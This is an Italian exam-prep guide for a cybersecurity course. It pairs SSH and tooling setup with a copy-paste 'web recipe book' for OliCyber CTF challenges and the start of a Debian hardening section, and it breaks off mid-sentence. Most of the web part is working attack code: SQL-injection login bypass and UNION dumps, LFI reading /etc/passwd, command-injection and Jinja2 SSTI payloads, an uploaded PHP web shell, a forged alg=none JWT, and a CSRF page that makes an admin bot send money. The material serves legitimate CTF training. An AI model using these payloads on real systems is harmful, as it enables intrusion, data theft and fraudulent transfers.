# Parte 0 — Bootstrap d'esame (SSH, clone, tool)

## Bootstrap d’esame (fai questo per primo)

Scenario: le challenge girano in **container/VM headless** (VirtualBox o
container); tu lavori dal **desktop Debian** dell’aula. Internet è
consentito, l’IA no. Obiettivo: essere operativo in 2 minuti, con **il
tool e questa guida** sulla macchina. Se il tool non si può usare, la
Parte I e la Parte II bastano da sole (§0.5 spiega il metodo manuale).

> **Com’è fatta la prova (pratica, 1h30).** 4 esercizi: **2 CTF web**
> (dalla lista OliCyber del prof — i titoli **in grassetto** su Moodle
> sono i più probabili) + **2 hardening** (dalla lista di domande sulla
> sicurezza del sistema). **Ne bastano 3 su 4**: scegli i 3 che ti
> riescono meglio. Consegna: per ogni esercizio uno **script bash** +
> una **descrizione** (la descrizione di solito non la leggono, ma se i
> comandi sono sbagliati sì). Su **VirtualBox non c’è copia-incolla**:
> apri **subito SSH** (§0.1) così lavori dal terminale del desktop e
> incolli normalmente. La teoria è a parte (~5 domande aperte, 1h).
> *(Controlla la mail organizzativa del prof.)*

### 0.1 Connetti via SSH

``` bash
# trova l'IP del target: dalla sua console  ip -4 a  /  hostname -I
# dal desktop, stessa rete:  nmap -sn 192.168.0.0/24
ssh utente@IP_TARGET            # o con chiave:  ssh -i ~/.ssh/esame utente@IP_TARGET
tmux                            # sessione persistente: un drop non uccide il lavoro (riattacco: tmux attach)
```

Se sulla target manca il server SSH:

``` bash
sudo apt install -y openssh-server && sudo systemctl enable --now ssh
```

Chiave senza password (una volta, dal desktop) e alias comodo:

``` bash
ssh-keygen -t ed25519 -f ~/.ssh/esame
ssh-copy-id -i ~/.ssh/esame.pub utente@IP_TARGET
printf 'Host esame\n  HostName IP_TARGET\n  User utente\n  IdentityFile ~/.ssh/esame\n' >> ~/.ssh/config
ssh esame
```

### 0.2 Clona il repo (il tool + i documenti)

Il repository è **pubblico**, quindi niente autenticazione:

``` bash
git clone https://github.com/MatteoTomassetti25/cysec_solver.git
cd cysec_solver
chmod +x solver
./solver            # TUI: 1) attacco WEB (inserisci URL)  2) HARDENING
```

Niente da installare: il tool è **Python 3 solo-stdlib**. Uso rapido non
interattivo:

``` bash
./solver http://<slug>.challs.olicyber.it/      # analizza e prova a risolvere da solo
./solver harden                                  # cheat-sheet hardening
```

Se la macchina target non ha Internet ma il desktop sì, portaci i file
via scp:

``` bash
scp -r ~/cysec_solver utente@IP_TARGET:~/
```

### 0.3 Snapshot SUBITO (prima di modificare, per l’hardening)

``` bash
# dall'hypervisor (scegli quello che hai):
VBoxManage snapshot "VM" take pre         # VirtualBox
virsh snapshot-create-as VM pre "pulito"  # KVM/libvirt
lxc snapshot C pre                         # LXD
# se sei solo DENTRO la macchina: versiona /etc con git
sudo apt install -y etckeeper && sudo etckeeper commit "stato iniziale"
```

### 0.4 Toolbox minimo (Internet consentito)

``` bash
# cosa c'e' / cosa manca
for t in curl python3 git nc jq; do command -v $t >/dev/null && echo "ok $t" || echo "MANCA $t"; done
# essenziali
sudo apt update && sudo apt install -y curl python3 git netcat-openbsd jq
# opzionali utili sul web
sudo apt install -y sqlmap ffuf exiftool binwalk
```

### 0.5 Se il tool non va: metodo manuale (copre tutta la Parte I)

Il tool automatizza, ma **questa guida basta da sola**. Imposta una
variabile con l’URL così i comandi sotto si copiano senza modifiche:

``` bash
export U=http://<slug>.challs.olicyber.it
```

Per OGNI challenge web parti sempre da questi **4 sguardi**, poi salta
alla sezione giusta della Parte I:

``` bash
# 1) SORGENTE (sblocca meta' delle challenge PHP)
curl -s "$U/?source"; curl -s "$U/?s"; curl -s "$U/index.phps"
# 2) HEADER (flag/indizi negli header, metodi ammessi)
curl -i "$U/"; curl -i -X OPTIONS "$U/"
# 3) COOKIE (ruolo / base64 / JSON manomettibile)
curl -i "$U/" | grep -i set-cookie
# 4) FILE NASCOSTI (backup, repo .git, robots)
curl -s "$U/robots.txt"; curl -s "$U/.git/HEAD"
```

Cosa hai visto → dove andare (Parte I):

| Indizio | Tipologia | Sezione |
|----|----|----|
| flag/indizio negli header, metodo strano | info nascosta | §1 |
| `Set-Cookie` con ruolo/numero/base64 | cookie/sessione | §2 |
| form di login, errore SQL | SQLi / type-juggle / NoSQL | §3 |
| campi `hidden` prezzo/ruolo | tampering | §4 |
| parametro = nome file | LFI / file disclosure | §5 |
| campo che finisce in shell / template | cmd injection / SSTI | §6 |
| form di upload | upload → RCE | §6b |
| `.git/HEAD` risponde | .git disclosure | §10b (Appendice A10) |
| token in URL / `/api/...` | IDOR / token prevedibile | §10 (A12) |
| cookie firmato `--<hmac>` / JWT | forging sessione | Appendice A3 |
| risposta più lenta coi char giusti | timing | §12 (A2) |

Ogni tipologia nella Parte I è un **blocco copia-incolla** pronto:
imposti `U`, incolli il blocco, se esce `flag{...}` hai finito. I casi
che non stanno in un singolo paste (crypto in console, SSRF, stego,
timing…) sono nella sezione finale “Casi che non sono un singolo paste”.


# Parte I — Ricettario Web (copia & incolla)

## Ricettario Web — copia & incolla (CySec P1)

**Come si usa.** Tu sei il solver: imposti l’URL una volta, poi per ogni
tipologia **incolli il blocco** nel terminale. Se compare `flag{...}`
hai finito; altrimenti passi alla tipologia dopo. I blocchi contengono
**solo comandi** (paste pulito e veloce): spiegazioni e cosa adattare
stanno nel testo *sopra* ogni blocco. Ogni blocco finisce con
`grep -aoE 'flag\{[^}]*\}'` (se non stampa nulla, non è quella
tipologia). Flag di `curl`: `-s` silenzia, `-k` ignora TLS, `-i` include
gli header.

**Imposta l’URL** una volta. Può essere **qualsiasi** indirizzo: un
IP:porta, un host, `localhost` dopo un tunnel. All’esame NON sarà il
dominio `challs.olicyber.it` (quello è la piattaforma di allenamento
online): sarà tipo `http://10.0.0.5:8080`. Tutti i blocchi funzionano
identici, basta che `U` sia giusto.

``` bash
U=http://IP:PORTA
```

**Se non raggiungi il sito** (challenge in container/VM headless).
Verifica prima:

``` bash
curl -i "$U/" | head -1
```

Se dà `200`/`3xx`/`4xx` sei a posto. Se dà errore o niente, di solito il
sito è legato a `localhost` **dentro** il container. Due vie (entrambe
semplici):

``` bash
ssh utente@IP_container
```

Sei dentro: imposti `U=http://localhost:PORTA` e incolli i blocchi lì.
Non sai la porta? `ss -tlnp` (oppure `sudo ss -tlnp`) elenca le porte in
ascolto. In alternativa, **tunnel** dal tuo desktop:

``` bash
ssh -L 8080:localhost:80 utente@IP_container
```

e poi dal desktop usi `U=http://localhost:8080`. Il solver e i blocchi
ignorano già il TLS, quindi un certificato self-signed (`https://`) non
è un problema.

------------------------------------------------------------------------

### Il metodo in 4 passi (leggi questo per primo)

1.  **Apri la challenge**, copia lo slug dall’URL (è la parte prima di
    `.challs.olicyber.it`) e incolla il comando `U=...` qui sopra con
    quello slug.
2.  **Incolla il blocco Triage (§0).** Guarda cosa risponde e cerca UN
    indizio: un cookie? un form di login? dei campi `hidden`? un
    parametro nell’URL? un form di upload?
3.  **Scegli la tipologia** con la tabella del Triage e apri la sua
    sezione (§1–§13).
4.  **Incolla il blocco della tipologia.** Se stampa `flag{...}` hai
    finito. Se non stampa nulla: adatta le variabili indicate sopra il
    blocco (`L`, `A`, `P`, `F`…) guardando il form nel Triage, oppure
    prova la tipologia successiva.

> Regola d’oro: **l’indizio lo trovi nel Triage, non a intuito.** Un
> form `method="post"` con username/password → §3. Un `Set-Cookie` o un
> gioco coi cookie → §2. Campi `hidden` con prezzo/id → §5. Un parametro
> tipo `?page=` → §6. E così via.

### 3 esempi completi (dall’apertura alla flag)

#### Esempio A — tipo “cookie” (§2)

**Passo 1 — Triage.** Imposti `U=http://click-me.challs.olicyber.it` e
incolli il Triage. Vedi:

> `<title>Shark Bait's Cookie Clicker Game!</title>` … un gioco che
> conta i **cookie**.

**Capisco:** è un gioco sui cookie → tipologia **Cookie (§2)**.

**Passo 2 — incolli il blocco §2.** Prova valori alti su nomi di cookie
comuni. Stampa:

> `flag{n3v3r_tru5t_c00k1e5}` ✅

#### Esempio B — tipo “login” (§3)

**Passo 1 — Triage.** `U=http://basic-sqli.challs.olicyber.it`. Vedi:

> `<form method="post" ...>` con `name="username"` e un campo
> `Password`.

**Capisco:** form di login → provo il **Login bypass (§3)**. Qui
l’endpoint è la home, quindi lascio `L="$U/"`.

**Passo 2 — incolli il blocco §3.** La risposta diventa:

> `Hello Admin ... flag{y0u_sh0uld_u53_pr3p4r3d_st4t3m3nt5}` ✅

#### Esempio C — tipo “negozio/prezzi” (§5)

**Passo 1 — Triage.** `U=http://shops.challs.olicyber.it`. Vedi più
volte:

> `<form action="buy.php">` con `name="id" value="0"` e
> `name="costo" value="10"` (campi **hidden**).

**Capisco:** campi hidden prezzo/id → tipologia **Tampering (§5)**.
L’`action` è `buy.php`, quindi imposto `A="$U/buy.php"`; provo l’oggetto
`id=2` (quello “premium”) col prezzo a 0.

**Passo 2 — incolli il blocco §5.** Stampa:

> `flag{gr4zi3_p3r_l_4cqu1st0}` ✅

### Se NON esce la flag — checklist

- **Istanza accesa?** `curl -i "$U/"` deve dare `200`. Se dà errore o
  niente, prova `https://` invece di `http://`, o ricontrolla lo slug.
- **Tipologia giusta?** Rileggi l’output del Triage e la tabella: forse
  è un’altra sezione.
- **Variabile da adattare?** Guarda nel Triage l’`action="..."` del form
  (→ `L`/`A`/`F`) e i `name="..."` dei campi (→ `P`). Mettili nella
  variabile `# <-- adatta` indicata sopra il blocco.
- **Più varianti:** i blocchi provano già più payload; se nessuno
  funziona, passa alla tipologia successiva della tabella.

------------------------------------------------------------------------

### 0. Triage — incolla sempre questo per primo

Scarica home+header, sorgenti/backup e file nascosti, salva in
`/tmp/triage.txt` e cerca subito la flag; poi elenca metodi HTTP,
cookie, form, parametri e commenti trovati.

``` bash
{ curl -sik "$U/"; for p in '?source' '?s' '?source=1' 'index.phps' 'index.php.bak' 'index.php~' 'robots.txt' 'sitemap.xml' '.git/HEAD' 'flag' 'flag.txt' 'backup.zip'; do echo "== /$p =="; curl -sk "$U/$p"; echo; done; } | tee /tmp/triage.txt | grep -aoE 'flag\{[^}]*\}'
curl -sik -X OPTIONS "$U/" | grep -i '^allow'
grep -aoiE "set-cookie:[^;]*|<form[^>]*>|name=\"[a-z_]+\"|action=\"[^\"]*\"|<!--.*-->" /tmp/triage.txt | sort -u
```

In base a cosa hai visto, vai alla tipologia:

| Visto nel triage                         | Vai a |
|------------------------------------------|-------|
| flag/indizio negli header, metodo strano | §1    |
| `Set-Cookie` (ruolo, numero, base64)     | §2    |
| form di login                            | §3    |
| `UNION`/errore SQL / dump                | §4    |
| campi `hidden` prezzo/ruolo              | §5    |
| parametro che sembra un file             | §6    |
| parametro che finisce in shell           | §7    |
| `{{...}}` riflesso / template            | §8    |
| form di upload                           | §9    |
| `/api/...` o `?id=`/`?token=`            | §10   |
| `.git/HEAD` risponde                     | §11   |
| `eyJ...` (JWT) o cookie `--<hmac>`       | §12   |
| risposta più lenta coi caratteri giusti  | §13   |

------------------------------------------------------------------------

### 1. Info nascosta (header / sorgente / robots / metodi)

**Quando:** flag o indizi fuori dalla pagina visibile (header, metodi,
sorgente, robots).

``` bash
curl -sik "$U/" | grep -aoE 'flag\{[^}]*\}'
for m in FLAG DEBUG PUT OPTIONS TRACE; do curl -sik -X $m "$U/"; done | grep -aoE 'flag\{[^}]*\}'
curl -sik "$U/robots.txt"; curl -sk "$U/?source"; curl -sk "$U/?s"
```

### 2. Cookie / sessione

**Quando:** c’è un `Set-Cookie` con un ruolo, un numero o del base64. Il
primo comando mostra il cookie; il secondo prova valori comuni su nomi
comuni.

``` bash
curl -sik "$U/" | grep -i set-cookie
for n in role admin is_admin user cookies session account premium level auth; do for v in admin true 1 0 999999 99999999; do curl -sk -H "Cookie: $n=$v" "$U/"; done; done | grep -aoE 'flag\{[^}]*\}'
```

**Cookie = base64 di un JSON** (es. `eyJ...` →
`{"user":"..","admin":false}`). **Adatta:** `C` = valore attuale del
cookie; nel 4° comando il nome del cookie (`session`) e il campo da
manomettere.

``` bash
C='IL_COOKIE'
echo "$C" | base64 -d; echo
NEW=$(echo -n '{"admin":true}' | base64 -w0)
curl -sk -H "Cookie: session=$NEW" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

### 3. Login bypass (SQLi / type juggle / NoSQL / magic hash)

**Quando:** c’è un form di login. **Adatta:** `L` = endpoint del login
(spesso `/` o `/login.php`, lo vedi dall’`action` nel triage).

``` bash
L="$U/"
for p in "admin'-- -" "admin'#" "' OR '1'='1'-- -" "' OR 1=1-- -" "admin') -- -"; do curl -sk --data-urlencode "username=$p" --data "password=x" "$L"; done | grep -aoE 'flag\{[^}]*\}'
curl -sk --data 'username=admin&password[]=' "$L" | grep -aoE 'flag\{[^}]*\}'
curl -sk -H 'Content-Type: application/json' --data '{"username":{"$ne":null},"password":{"$ne":null}}' "$L" | grep -aoE 'flag\{[^}]*\}'
```

**Magic hash:** se il sorgente mostra `md5($x)==` (confronto loose), un
input il cui md5 inizia per `0e` passa. `240610708` ha md5 `0e462...`.

``` bash
curl -sk --data-urlencode "password=240610708" "$L" | grep -aoE 'flag\{[^}]*\}'
```

### 4. SQLi: estrarre dati (UNION)

**Quando:** un parametro entra in una query e leggi l’output.
**Adatta:** `P` = parametro iniettabile; nei comandi UNION il numero di
colonne (es. 3) e `TAB`/`COL` trovati ai passi prima. Il 1° comando
trova quante colonne ci sono.

``` bash
P=id
for n in 1 2 3 4 5; do curl -sk "$U/?$P=1 ORDER BY $n-- -" | grep -qi error && { echo "col < $n"; break; }; done
curl -sk "$U/?$P=0 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- -"
curl -sk "$U/?$P=0 UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='TAB'-- -"
curl -sk "$U/?$P=0 UNION SELECT 1,COL,3 FROM TAB-- -" | grep -aoE 'flag\{[^}]*\}'
```

**Blacklist** che toglie `UNION/SELECT/FROM` una volta sola → **annida**
le parole: `UNUNIONION`, `SELSELECTECT`, `FRFROMOM` (anche dentro i nomi
di tabella/colonna).

### 5. Tampering (prezzo / ruolo / campi hidden)

**Quando:** un form ha campi `hidden` (prezzo, id, ruolo) o un pulsante
“compra”. **Adatta:** `A` = `action` del form; `id=2` → l’id
dell’oggetto che dà la flag.

``` bash
A="$U/buy.php"
for f in 'costo=0' 'price=0' 'prezzo=0' 'amount=0' 'admin=1' 'role=admin' 'saldo=999999' 'is_admin=true'; do curl -sk --data "id=2&$f" "$A"; done | grep -aoE 'flag\{[^}]*\}'
```

### 6. LFI / lettura file

**Quando:** un parametro contiene un nome di file/pagina. **Adatta:**
`P` = nome del parametro (`page`, `file`, `f`, `lang`…). L’output di
`php://filter` è base64: decodificalo con
`echo 'LA_STRINGA' | base64 -d` per leggere dov’è la flag.

``` bash
P=page
for v in 'php://filter/convert.base64-encode/resource=index.php' '../../../../etc/passwd' '/flag' '/flag.txt' '....//....//....//etc/passwd'; do echo "== $v =="; curl -sk "$U/?$P=$v"; echo; done | grep -aiE 'flag\{|root:.*:0:0'
```

### 7. Command injection

**Quando:** un parametro finisce in un comando di sistema (ping, dns,
convert…). **Adatta:** `P` = parametro vulnerabile. Se ci sono
**filtri**: spazio → `${IFS}` o `%09` (TAB); parola vietata (`flag`) →
`fl'a'g`; trova il file → `find${IFS}/${IFS}-iname${IFS}'fl*g*'`.

``` bash
P=host
for s in ';cat /flag*' '|cat /flag*' '$(cat /flag*)' '`cat /flag*`' $'\ncat /flag*'; do curl -sk --data-urlencode "$P=127.0.0.1$s" "$U/"; done | grep -aoE 'flag\{[^}]*\}'
```

### 8. SSTI (template injection)

**Quando:** quello che scrivi viene “calcolato” (es. `{{7*7}}` → `49`).
**Adatta:** `P` = parametro riflesso. Se il 1° comando stampa
`SSTI Jinja2`, usa il 2°; altri motori: `${7*7}`, `<%= 7*7 %>`,
`#{7*7}`.

``` bash
P=name
curl -sk --data-urlencode "$P={{7*7}}" "$U/" | grep -q 49 && echo "SSTI Jinja2"
curl -sk --data-urlencode "$P={{cycler.__init__.__globals__.os.popen('cat /flag*').read()}}" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

### 9. Upload → web shell (RCE)

**Quando:** puoi caricare un file. **Adatta:** `F` = `action` del form
di upload. Il blocco carica una shell PHP (anche con magic bytes +
doppia estensione se filtra) e stampa il path dove è finita.

``` bash
F="$U/"
echo '<?php system($_GET["c"]);?>' > /tmp/s.php
printf 'GIF89a;\n<?php system($_GET["c"]);?>' > /tmp/s.gif.php
for up in '/tmp/s.php;type=image/png' '/tmp/s.gif.php;type=image/gif'; do curl -sik -F "file=@$up" "$F" | grep -aioE '/[a-z0-9_./-]*uploads?/[a-z0-9_./-]+\.ph[a-z0-9]*'; done
```

Poi **sostituisci `<path>`** con quello stampato sopra ed esegui:

``` bash
curl -sk "$U/uploads/<path>/s.php?c=cat+/flag*" | grep -aoE 'flag\{[^}]*\}'
```

### 10. IDOR / token prevedibile (API)

**Quando:** URL tipo `/api/.../<id>` o un `?token=`. Il 1° blocco scorre
gli id; il 2° rigenera un token base64 per `admin`. **Adatta:** i path
`api/note`/`api/user` e l’endpoint del token.

``` bash
for i in $(seq 0 30); do curl -sk "$U/api/note/$i"; curl -sk "$U/api/user/$i"; done | grep -aoE 'flag\{[^}]*\}'
```

``` bash
T=$(echo -n admin | base64); curl -sk "$U/change-password.php?token=$T" | grep -aoE 'flag\{[^}]*\}'
```

### 11. .git esposto

**Quando:** `curl "$U/.git/HEAD"` risponde `ref: ...`. Il 1° comando
clona e cerca la flag; se il clone non va (niente listing), il 2° mostra
gli hash dei commit da leggere a mano.

``` bash
rm -rf /tmp/g && git clone "$U/.git" /tmp/g 2>/dev/null && grep -raoE 'flag\{[^}]*\}' /tmp/g
curl -sk "$U/.git/logs/HEAD"
```

### 12. JWT / cookie firmato

**Quando:** token `eyJ...` (JWT) o cookie con `--<hmac>` (Rack) / `.`
(Flask). Il blocco forgia un JWT `alg=none` (firma vuota) con
`admin=true`. Se il server vuole una firma vera ma il secret è debole:
`jwt_tool -C -d /usr/share/dict/words <token>` (JWT) oppure
`flask-unsign --unsign --wordlist ...` e poi
`--sign --cookie "{'admin':True}" --secret <trovato>`.

``` bash
H=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
B=$(echo -n '{"admin":true,"user":"admin"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sk -H "Authorization: Bearer $H.$B." "$U/" | grep -aoE 'flag\{[^}]*\}'
```

### 13. Timing (confronto char-by-char)

**Quando:** la risposta è più lenta quando indovini un carattere.
**Adatta:** `P` = parametro, `K` = prefisso noto. Scopre un carattere
alla volta (il più lento) finché trova `}`.

``` bash
P=flag; K='flag{'
for pos in $(seq 1 40); do best=''; bt=0
  for c in {a..z} {0..9} _ '}'; do
    t=$( { /usr/bin/time -p curl -so /dev/null --data-urlencode "$P=$K$c" "$U/"; } 2>&1 | awk '/real/{print $2}')
    awk "BEGIN{exit !($t>$bt)}" && { bt=$t; best=$c; }; done
  K="$K$best"; echo "$K"; [ "$best" = '}' ] && break; done
```

------------------------------------------------------------------------

### Scenari a più passi (login / redirect / upload+LFI)

Alcune challenge non ti danno la flag dalla home: prima c’è un
**login**, un **redirect** (`302 -> /login.php`) o un flusso tipo
**upload poi `?page=`**. Il solver automatico si ferma su quel confine;
tu lo superi con un **cookie jar** condiviso (`-c` lo scrive, `-b` lo
riusa):

``` bash
J=/tmp/c.jar; rm -f "$J"
curl -sk -c "$J" --data "username=admin&password=admin" "$U/login.php"
curl -sk -b "$J" "$U/" | grep -aoE 'flag\{[^}]*\}'
```

Sei “dentro”: da qui **ri-fai il triage** sull’area autenticata (sempre
con `-b "$J"`) e applichi il blocco della tipologia che vedi,
aggiungendo `-b "$J"` a ogni `curl`. Esempio upload+LFI (`?page=` che
include un file):

``` bash
curl -sk -b "$J" "$U/?page=php://filter/convert.base64-encode/resource=upload.php"
curl -sk -b "$J" "$U/?page=/flag"
```

Se il login non passa, prima prova il **§3 (login bypass)** per entrare,
poi riusa il jar.

### Classi NON auto-risolvibili (logica importi / PoW / bot OOB)

Qui nessun tool non-IA chiude da solo: il solver automatizza il massimo e stampa
una ricetta numerata. Passi meccanici copia-incolla.

**Logica importi** (bank/shop/voting): il solver prova negativo/zero/overflow/race.
Se blocca il bonifico **a te stesso**, registra un 2° conto e mandagli un importo
**negativo** (spesso accredita il mittente):

```bash
curl -s -c m.jar "$U/signup" --data-urlencode 'username=mule' --data-urlencode 'password=pw1234'
curl -s -c m.jar "$U/login"  --data-urlencode 'username=mule' --data-urlencode 'password=pw1234'
curl -s -b m.jar "$U/sendmoney" --data-urlencode 'to=IL_TUO_UTENTE' --data-urlencode 'amount=-1000' --data-urlencode 'description=x'
```

**Gate Proof-of-Work**: risolvi `sha256` col prefisso di N hex mostrato dalla pagina
(nonce che *finisce*/*inizia* col prefisso):

```bash
PFX=abcde   # <-- il prefisso mostrato (cambia ogni volta)
python3 -c "import hashlib,itertools
for n in itertools.count():
    if hashlib.sha256(str(n).encode()).hexdigest().endswith('$PFX'): print(n); break"
```

**OOB "un bot (admin) apre il tuo link"**: serve un tuo host raggiungibile dal bot
**in http** (una pagina `https` che posta verso una challenge `http` è bloccata =
*mixed content*). La via è la **CSRF**: il bot loggato fa un'azione sensibile verso di te.
Nel LAB, 3 passi:

```bash
# 1) pagina CSRF (metti CHALLENGE e il TUO utente; piu' importi: il primo <= saldo passa)
cat > index.html <<'EOF'
<script>for (const a of [1000000,100000,10000,1000,100])
  fetch("http://CHALLENGE/sendmoney",{method:"POST",mode:"no-cors",credentials:"include",
    headers:{"Content-Type":"application/x-www-form-urlencoded"},
    body:"to=IL_TUO_UTENTE&amount="+a+"&description=cv"});</script>
EOF
# 2) servila in http sul tuo IP di rete
python3 -m http.server 8000
# 3) (altro terminale) login + PoW + invio URL, tutto in uno:
./solver oob 'http://CHALLENGE/' http://TUO_IP_LAN:8000/
```

Il bot apre il link → ricontrolli il tuo saldo, la flag è lì. Da casa (NAT) serve una
**VPS** che serva lo stesso `index.html` in http; un tunnel **https** non va.

### Casi che non sono un singolo paste (procedura breve)

- **Crypto lato client** (chiave/AES nel JS): apri la console (F12) e
  chiama la funzione della pagina, oppure
  `echo 'U2FsdGVk...' | openssl enc -aes-256-cbc -d -a -pass pass:CHIAVE -md md5`.
- **SSRF + proof-of-work**: risolvi la PoW (sha256 con N zeri), poi fai
  fetchare al server un URL interno (`http://127.0.0.1/…`,
  `file:///flag`).
- **Random/firma prevedibile**: se il seme è il tempo (`srand(time())`,
  `mt_rand`), riproduci la sequenza con lo stesso seme e rigenera il
  token.
- **Stego** (flag in un’immagine): `strings img`, `exiftool img`,
  `binwalk -e img`, `zsteg img.png`.
- **Simon-says / protocollo**: fai *esattamente* ciò che dice la pagina
  (es. `curl --data 'gabibbo=angry' "$U/"`).
- **Download a catena**: segui il token “successivo” di ogni blocco a
  piena velocità con un loop.

### Scenari web non coperti → genera lo scheletro (`./solver scenari`)

Se la tecnica non esce dall’analisi automatica, il solver ti crea uno
**script-base guidato** (placeholder `<<<…>>>` da sostituire + commenti
`# >>>` che spiegano i passi): lo adatti e lo lanci subito, senza
dipendere da tool esterni. Da TUI: menu principale → **3** (SCENARI); da
shell: `./solver scenari` (lista) poi `./solver scenari <n>`.

| \# | Scenario | Quando |
|----|----|----|
| 1 | Richiesta web su misura | replay/tamper di una richiesta qualsiasi (metodo, header, cookie, body) |
| 2 | XXE | l’endpoint accetta XML → leggi `/etc/passwd`, `/flag`, sorgenti |
| 3 | SSRF out-of-band | un parametro fa scaricare al server un URL che gli dai tu |
| 4 | GraphQL | introspection dello schema + dump dei campi |
| 5 | SQLi blind | estrazione char-by-char (boolean/time) con oracolo da adattare |
| 6 | Race condition | stessa azione in parallelo (doppio riscatto, voto multiplo) |
| 7 | CSRF / OOB (bot admin apre il tuo link) | pagina che fa agire il bot verso di te + ricetta lab |
| 8 | Deserializzazione | placeholder richiesta + guida alla gadget chain |


# Parte I.C — Soluzioni per le challenge consigliate (copia-incolla)

Metti l'URL una volta sola, poi incolla la riga della challenge:

``` bash
U="http://NOME.challs.olicyber.it/"     # oppure l'URL che ti danno
```

**Regola:** per quasi tutte basta `./solver "$U"` (l'auto prova tutte le
tecniche e si ferma alla flag). Qui sotto, per ogni challenge consigliata, la
**pista sicura** e il paste manuale dove l'auto potrebbe non bastare. La flag è
sempre la stringa `flag{...}` / `oli{...}` che compare nell'output.

## Web — risolte dall'auto (`./solver "$U"`)

| Challenge | Tecnica (§ ricettario) | Cosa fa l'auto / paste manuale di riserva |
|---|---|---|
| **Headache** | metodo/header HTTP (§1) | prova `HEAD/PUT/...`; manuale: `curl -sI "$U"` e `curl -s -X HEAD -i "$U"` → flag in un header |
| **Sito Vuoto** | info nel sorgente (§1) | legge commenti/frammenti; manuale: `curl -s "$U" \| grep -aoiE 'flag\{[^}]*\}'` |
| **Rick Roller** | redirect non seguito (§1) | legge il corpo SENZA seguire il 3xx; manuale: `curl -s "$U" \| grep -ao 'flag{[^}]*}'` |
| **Basic SQLi** | login bypass (§3) | inietta `' OR 1=1-- -`; manuale: form login con `username=admin'-- -` |
| **Flags shop / MEME SHOP** | tampering prezzo/ruolo (§5) | manomette prezzo/quantità/ruolo nel POST o nel cookie |
| **Cookie Monster Army** | cookie firmato / swap identità (§2,§12) | cracca il secret e rifirma, o scambia il tuo user→`admin` nel cookie base64 |
| **Admin's secret** | JWT a secret debole (§12) | cracca HS256 **offline** sul token e rifirma coi claim admin |
| **TIMP** | command injection con bypass (§7) | campo `cmd`: `ech${IFS}...` e `echo <b64>\|base64 -d\|sh` (bypassa filtri spazi) |
| **Light or Dark?** | LFI con bypass (§6) | prova `%00.css` e `.../` sul parametro file |
| **Shells' Revenge** | upload → web shell (§9) | carica shell PHP (magic bytes) ed esegue `cat /flag*` |
| **Shells' Revenge 2** | upload → **include** (§9) | la dir upload non esegue PHP → include la shell via `?page=uploads/.../s.php&c=cat /flag*` |
| **A TOO small reminder** | session-id basso (§2,§10) | prova id sessione `0,1,2..40` (nota altrui/admin) |
| **Password Changer 3000** | token=base64(identità) (§10) | prova `?token=` con base64 di `admin/1/0` → cambi la pw altrui |
| **I got magic** | magic bytes / magic hash (§3,§9) | upload immagine-finta o hash `0e...`==`0e...` |
| **C style login** | type juggle `password[]` (§3) | manda `password[]=` come array (strcmp→0) |
| **EasyNotes** | IDOR / enumerazione id (§10) | scorre `/api/note/<id>` e simili finché trova la nota con la flag |
| **Pincode** | brute del PIN | prova tutti i PIN 0000–9999 |
| **NFT gallery** | parametro-array (§5,§6) | `?id[]=../flag.txt` (rompe il controllo e legge il file) |

Verifica (web): la soluzione è corretta quando compare `flag{...}`. Se l'auto la
trova ma non sei sicuro di quale pista l'ha prodotta, rilancia con `./solver "$U"`
e guarda la riga `[FLAG] ... (via ...)`.

## Web — che richiedono un passo manuale

| Challenge | Perché | Come |
|---|---|---|
| **Time is Key / If you have no time...** | timing / race | §13 (timing char-by-char) o azione in parallelo; adatta l'oracolo |
| **Click Me / virtualBank** | logica + bot OOB | §"Classi NON auto-risolvibili": pagina CSRF servita in http sul tuo IP + login/PoW |
| **Sn4ck sh3nan1gans** | SQLi blind via cookie | §4/§scenari: UNION o estrazione char-by-char con oracolo da adattare |
| **Gabibbo Says** | sequenza "simon says" | leggi la sequenza richiesta nel corpo e rimandala (script con `requests`/`curl` in loop) |
| **FlagDownloader 1 / Flag Pass** | catena multi-step | segui il token/`next` di risposta in risposta (loop `while`), vedi §scenari |

Non coperte (fuori scope web del tool, da fare a mano): **Sound of Silence**
(stego audio), **ZioFrank**, **Curious George**, **FrittoMisto 1** — serve il
sorgente/consegna per la tecnica esatta.

---

# Parte II — Hardening di sistema (Debian 13)

## CySec P1 — Hardening (prova pratica, Debian 13)

Soluzione passo-passo di **tutti** gli esercizi di hardening del prof.
Ambiente: VM **Debian 13 (trixie)**. Regola d’oro: i file sudoers si
modificano SEMPRE con `sudo visudo -f /etc/sudoers.d/NOME` (valida la
sintassi prima di salvare; un sudoers rotto ti blocca sudo).

Legenda verifica: `#` = da root, `$` = da utente non privilegiato.

> **Scenario d’esame (dal prof):** una **VM Debian** avviata con
> **VirtualBox** sul PC del lab. Ti vengono dati più esercizi (**non
> serve farli tutti** per il massimo). La **consegna è UNO script bash
> per esercizio**, che risolve tutto in automatico. L’utente fornito è
> in **sudoers con NOPASSWD**, quindi dentro gli script usi `sudo` senza
> inserire password; gli script si lanciano **dalla home** di
> quell’utente. La VM ha **SSH già attivo** per il copia-incolla.
> Nessuna assistenza su SSH / desktop Linux / avvio VM. **Internet sì,
> IA no** (log attivi).
>
> Quindi: `./solver` **genera lo script di ogni esercizio** (opzione
> `g`, oppure `./solver es N`); tu adatti i parametri in cima, lo
> **provi su uno snapshot/clone pulito** e lo consegni. La §0 copre SSH,
> snapshot e consegna; le §1+ spiegano ogni esercizio.

------------------------------------------------------------------------

### 0. Setup: SSH subito + snapshot + modifiche reversibili

#### 0.1 Entrare via SSH nella VM/container headless

Dal desktop. Prima trova l’IP della macchina target (dalla sua console:
`ip -4 a` o `hostname -I`; dal desktop sulla stessa rete:
`nmap -sn 192.168.0.0/24`).

``` bash
# sulla target, se sshd non c'e':
sudo apt install -y openssh-server && sudo systemctl enable --now ssh

# dal desktop: chiave (meglio della password) e copia
ssh-keygen -t ed25519 -f ~/.ssh/esame            # una volta
ssh-copy-id -i ~/.ssh/esame.pub utente@IP_TARGET  # chiede la password 1 volta
ssh -i ~/.ssh/esame utente@IP_TARGET              # dentro
```

Alias comodo in `~/.ssh/config` (poi basta `ssh esame`):

    Host esame
        HostName IP_TARGET
        User utente
        IdentityFile ~/.ssh/esame

**Lavora dentro una sessione persistente** così una disconnessione non
